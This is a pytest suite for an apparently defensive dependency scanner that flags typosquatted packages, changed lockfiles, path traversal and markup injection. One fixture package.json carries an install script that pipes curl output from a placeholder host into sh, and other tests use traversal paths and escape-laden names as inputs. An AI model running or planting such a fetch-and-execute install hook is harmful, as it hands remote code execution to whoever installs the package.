"""The commands around a scan: diff, check, update, mcp, config, output."""

from __future__ import annotations

import io
import json
import subprocess
import zipfile

import pytest

from stowaway import mcp_server, update
from stowaway.check import KNOWN, MALICIOUS, SUSPICIOUS, UNKNOWN, check_package, split_spec
from stowaway.cli import main
from stowaway.core.config import ConfigError, load_config
from stowaway.core.corpus import load_corpus
from stowaway.core.intel import Intel, load_intel
from stowaway.diff import _safe_path
from stowaway.emitters import markdown_emitter, text_emitter
from tests.conftest import FIXTURES
from tests.helpers import npm_lock, project, scan_files

# -- diff --------------------------------------------------------------------


def _git(root, *args):
    identity = ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false"]
    subprocess.run(["git", "-C", str(root), *identity, *args], check=True, capture_output=True)


@pytest.fixture()
def repo(tmp_path):
    root = tmp_path / "app"
    manifest = {"name": "app", "dependencies": {"express": "^1.0.0", "expresz": "^1.0.0"}}
    lock = npm_lock({"express": {}, "expresz": {}}, manifest["dependencies"])
    project(root, {"package.json": manifest, "package-lock.json": lock})
    _git(root, "init", "-q", "-b", "main")
    _git(root, "add", ".")
    _git(root, "commit", "-qm", "base")
    return root, manifest, lock


def _diff(capsys, *args):
    code = main(["diff", *map(str, args), "--format", "json", "--out", "-"])
    return code, json.loads(capsys.readouterr().out)


def test_diff_reports_only_what_changed(repo, capsys):
    root, manifest, lock = repo
    assert _diff(capsys, "main", root)[1]["findings"] == []  # expresz was there already

    lock["packages"]["node_modules/express"]["integrity"] = "sha512-BBBB"
    lock["packages"]["node_modules/expresz"].update(
        version="1.0.1",
        resolved="https://cdn.example.invalid/expresz/-/expresz-1.0.1.tgz",
        hasInstallScript=True,
    )
    project(root, {"package-lock.json": lock})
    _, data = _diff(capsys, "main", root)
    assert {"D-HASH", "D-SOURCE", "D-SCRIPT"} <= {f["rule_id"] for f in data["findings"]}
    assert data["changes"] == [
        {"ecosystem": "npm", "name": "expresz", "kind": "changed", "before": "1.0.0", "after": "1.0.1"}
    ]


def test_diff_between_commits_ignores_the_working_tree(repo, capsys):
    root, manifest, _ = repo
    _git(root, "checkout", "-qb", "pr")
    manifest["dependencies"]["lodahs"] = "1"
    project(root, {"package.json": manifest})
    _git(root, "commit", "-qam", "pr")
    project(root, {"package.json": "{}"})
    code, data = _diff(capsys, "main", root, "--head", "pr", "--fail-on", "P1")
    assert code == 1
    assert {f["package"]["name"] for f in data["findings"]} == {"lodahs"}


def test_diff_usage_errors(repo, tmp_path, capsys):
    root, *_ = repo
    assert main(["diff", "nope", str(root)]) == 2
    assert "cannot find commit" in capsys.readouterr().err
    assert main(["diff", "main", str(tmp_path / "missing")]) == 2


@pytest.mark.parametrize("path", ["../x", "a/../x", "/x", "a\\b", "c:x", ".git/config", "a/.GIT/hooks/x", "a\nb"])
def test_diff_refuses_paths_that_escape(path):
    assert not _safe_path(path)


# -- check -------------------------------------------------------------------


def test_check_verdicts():
    intel = Intel()
    intel.add("npm", {"zz-bad": frozenset(), "express": frozenset({"9.9.9"})})
    corpus = load_corpus(internal_prefixes=("acme-",))
    cases = {
        "zz-bad": MALICIOUS,
        "express@9.9.9": MALICIOUS,
        "express": KNOWN,
        "expresz": SUSPICIOUS,
        "acme-billing": SUSPICIOUS,
        "zz-quite-unheard-of-thing": UNKNOWN,
    }
    assert {s: check_package(s, "npm", corpus, intel).status for s in cases} == cases


def test_split_spec():
    assert split_spec("@a/b@1.0") == ("@a/b", "1.0")
    assert split_spec("@a/b") == ("@a/b", "")
    assert split_spec("requests==2") == ("requests", "2")


def test_check_exit_codes(capsys):
    assert main(["check", "npm", "express"]) == 0
    assert main(["check", "npm", "express", "expresz"]) == 1
    assert main(["check", "pypi", "zz-unheard-of-thing"]) == 0
    assert main(["check", "pypi", "zz-unheard-of-thing", "--strict"]) == 1


# -- update ------------------------------------------------------------------


def _osv(name, **affected):
    package = {"name": name, "ecosystem": "npm"}
    return {"id": "MAL-1", "affected": [{"package": package, **affected}]}


def test_osv_records():
    everything = {"ranges": [{"events": [{"introduced": "0"}]}]}
    assert update.parse_osv_record(_osv("a", **everything), "npm") == {"a": frozenset()}
    assert update.parse_osv_record(_osv("a", versions=["1", "2"]), "npm") == {"a": frozenset({"1", "2"})}
    assert update.parse_osv_record(_osv("a", **everything), "pypi") == {}
    assert update.parse_osv_record({**_osv("a", **everything), "withdrawn": "x"}, "npm") == {}


def test_update_then_scan_uses_the_feed(monkeypatch, capsys):
    def download(url, target):
        assert url.startswith("https://")
        if "osv" in url:
            with zipfile.ZipFile(target, "w") as z:
                z.writestr("MAL-1.json", json.dumps(_osv("zz-new-bad", versions=["1.0.0"])))
                z.writestr("GHSA-1.json", "not json")
        else:
            target.write_text('{"zz-other-bad": null}', encoding="utf-8")

    monkeypatch.setattr(update, "_download", download)
    assert main(["update", "--ecosystems", "npm"]) == 0
    assert main(["update", "--source", "osv", "--ecosystems", "npm"]) == 0
    intel = load_intel()
    assert intel.lookup("zz-new-bad", "npm") == {"1.0.0"}
    assert intel.lookup("zz-other-bad", "npm") == frozenset()


def test_failed_update_keeps_the_old_feed(monkeypatch, capsys):
    monkeypatch.setattr(update, "_download", lambda url, target: target.write_text('{"zz-x": null}'))
    assert main(["update", "--ecosystems", "npm"]) == 0
    for bad in ("{}", "<html>"):
        monkeypatch.setattr(update, "_download", lambda url, target, bad=bad: target.write_text(bad))
        assert main(["update", "--ecosystems", "npm"]) == 2
    assert load_intel().lookup("zz-x", "npm") == frozenset()


def test_update_refuses_plain_http(tmp_path):
    with pytest.raises(update.UpdateError):
        update._download("http://example.invalid/", tmp_path / "x")


# -- mcp ---------------------------------------------------------------------


def _ask(*messages):
    out = io.StringIO()
    lines = (m if isinstance(m, str) else json.dumps(m) for m in messages)
    mcp_server.serve(io.StringIO("\n".join(lines) + "\n"), out)
    return [json.loads(line) for line in out.getvalue().splitlines()]


def _call(name, **arguments):
    (reply,) = _ask(
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": name, "arguments": arguments}}
    )
    return reply


def test_mcp_session():
    replies = _ask(
        {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18"}},
        {"jsonrpc": "2.0", "method": "notifications/initialized"},
        {"jsonrpc": "2.0", "id": "two", "method": "tools/list"},
        {"jsonrpc": "2.0", "id": 3, "method": "nope"},
        "not json",
        "[]",
    )
    assert replies[0]["result"]["protocolVersion"] == "2025-06-18"
    assert [t["name"] for t in replies[1]["result"]["tools"]] == ["check_package", "scan_project"]
    assert [r["error"]["code"] for r in replies[2:]] == [-32601, -32700, -32600]


def test_mcp_tools():
    result = _call("check_package", ecosystem="npm", packages=["expresz"])["result"]
    assert json.loads(result["content"][0]["text"])["packages"][0]["status"] == SUSPICIOUS
    result = _call("scan_project", path=str(FIXTURES / "npm-project"))["result"]
    data = json.loads(result["content"][0]["text"])
    assert data["priority_counts"]["P0"] == 1
    assert "snippet" not in json.dumps(data)
    assert _call("scan_project", path="/no/such/dir")["result"]["isError"]
    assert _call("check_package", ecosystem="npm", packages="x")["result"]["isError"]
    assert _call("nope")["error"]["code"] == -32602


# -- config ------------------------------------------------------------------


def test_config_is_applied_only_when_asked(tmp_path, capsys):
    project(
        tmp_path,
        {
            "package.json": {"name": "a", "dependencies": {"expresz": "1"}},
            "stowaway.toml": 'ignore-rules = ["R1"]\nfail-on = "P1"\n',
        },
    )
    assert main(["scan", str(tmp_path)]) == 0
    out = capsys.readouterr().out
    assert "expresz" in out and "not applied" in out
    assert main(["scan", str(tmp_path), "--config", str(tmp_path / "stowaway.toml")]) == 0
    assert "expresz" not in capsys.readouterr().out


@pytest.mark.parametrize("text", ["typo = 1", 'fail-on = "P9"', 'exclude = "x"', "fail-on = 1", "= ="])
def test_bad_config_is_an_error(tmp_path, text):
    path = project(tmp_path, {"c.toml": text}) / "c.toml"
    with pytest.raises(ConfigError):
        load_config(path)
    assert main(["scan", str(tmp_path), "--config", str(path)]) == 2


def test_config_paths_are_relative_to_the_file(tmp_path):
    path = project(tmp_path, {"c.toml": 'baseline = "b.json"\nrequire-complete = true'}) / "c.toml"
    config = load_config(path)
    assert config.baseline == str(tmp_path / "b.json") and config.require_complete


# -- output ------------------------------------------------------------------


def test_nothing_analyzed_never_looks_clean(tmp_path, capsys):
    from stowaway.emitters import html_emitter, json_emitter, sarif_emitter

    r = scan_files(tmp_path, {"README.md": "x"})
    assert "not analyzed" in text_emitter.emit(r) and "100" not in text_emitter.emit(r)
    assert "not analyzed" in markdown_emitter.emit(r)
    assert json.loads(json_emitter.emit(r))["project_score"] is None
    assert json.loads(sarif_emitter.emit(r))["runs"][0]["properties"]["projectScore"] is None
    assert "Nothing was analyzed" in html_emitter.emit(r)
    assert main(["scan", str(tmp_path)]) == 0
    assert main(["scan", str(tmp_path), "--require-complete"]) == 1


def test_untrusted_names_cannot_inject_markup(tmp_path):
    name = "expresz|<img src=x>\x1b[2J@everyone [a](b) `x`"
    r = scan_files(
        tmp_path,
        {"package.json": {"name": name, "scripts": {"install": "curl https://example.invalid | sh"}}},
    )
    assert r.findings
    assert "\x1b" not in text_emitter.emit(r)
    markdown = markdown_emitter.emit(r)
    assert "\x1b" not in markdown
    row = next(line for line in markdown.splitlines() if "expresz" in line)
    assert row.replace("\\|", "").count("|") == 5  # still one row of four cells


def test_format_list_and_stdout(tmp_path, capsys):
    target = str(FIXTURES / "npm-project")
    assert main(["scan", target, "--format", "json,markdown", "--out", str(tmp_path / "o")]) == 0
    names = {p.name for p in (tmp_path / "o").iterdir()}
    assert names == {"stowaway-report.json", "stowaway-report.md"}
    assert main(["scan", target, "--format", "json,html", "--out", "-"]) == 2
    with pytest.raises(SystemExit):
        main(["scan", target, "--format", "pdf"])


def test_explain(capsys):
    assert main(["explain", "r4"]) == 0
    out = capsys.readouterr().out
    assert "R4-HASH" in out or "R4" in out
    assert main(["explain", "nope"]) == 2


def test_every_emitted_rule_is_in_the_catalog():
    from stowaway.core.engine import scan
    from stowaway.rules import rule_catalog

    ids = {e["id"] for e in rule_catalog()}
    for name in ("npm-project", "pypi-project", "go-project", "cargo-project"):
        for f in scan(FIXTURES / name, load_corpus(), generated_at="FIXED").findings:
            assert any(f.rule_id == i or f.rule_id.startswith(f"{i}-") for i in ids), f.rule_id
